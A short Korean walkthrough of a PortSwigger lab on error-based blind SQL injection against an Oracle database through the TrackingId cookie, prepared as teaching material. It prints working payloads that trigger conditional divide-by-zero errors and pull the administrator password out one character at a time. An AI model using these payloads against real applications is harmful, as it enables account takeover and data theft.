# Blind SQLi: 조건부 에러

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

응답 문구 차이가 없을 때, 조건이 참이면 **DB 에러**(500)를 일으켜 참/거짓을 구분한다.

## 정찰

이 랩은 Oracle이며, `TrackingId` 쿠키가 쿼리에 들어간다. 참일 때만 1/0 같은 에러를 유발한다.

```
xyz' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)=''   → 500 에러
xyz' AND (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)=''   → 정상
```

## 풀이

조건부에 비밀번호 비교를 넣어 한 글자씩 추출한다.

```
xyz' AND (SELECT CASE WHEN (username='administrator' AND SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM users)=''
```

500이 뜨면 그 글자가 맞다.

## 포인트

- "결과가 다름"이 아니라 "에러냐 아니냐"가 신호다. 응답 코드/길이로 구분한다.
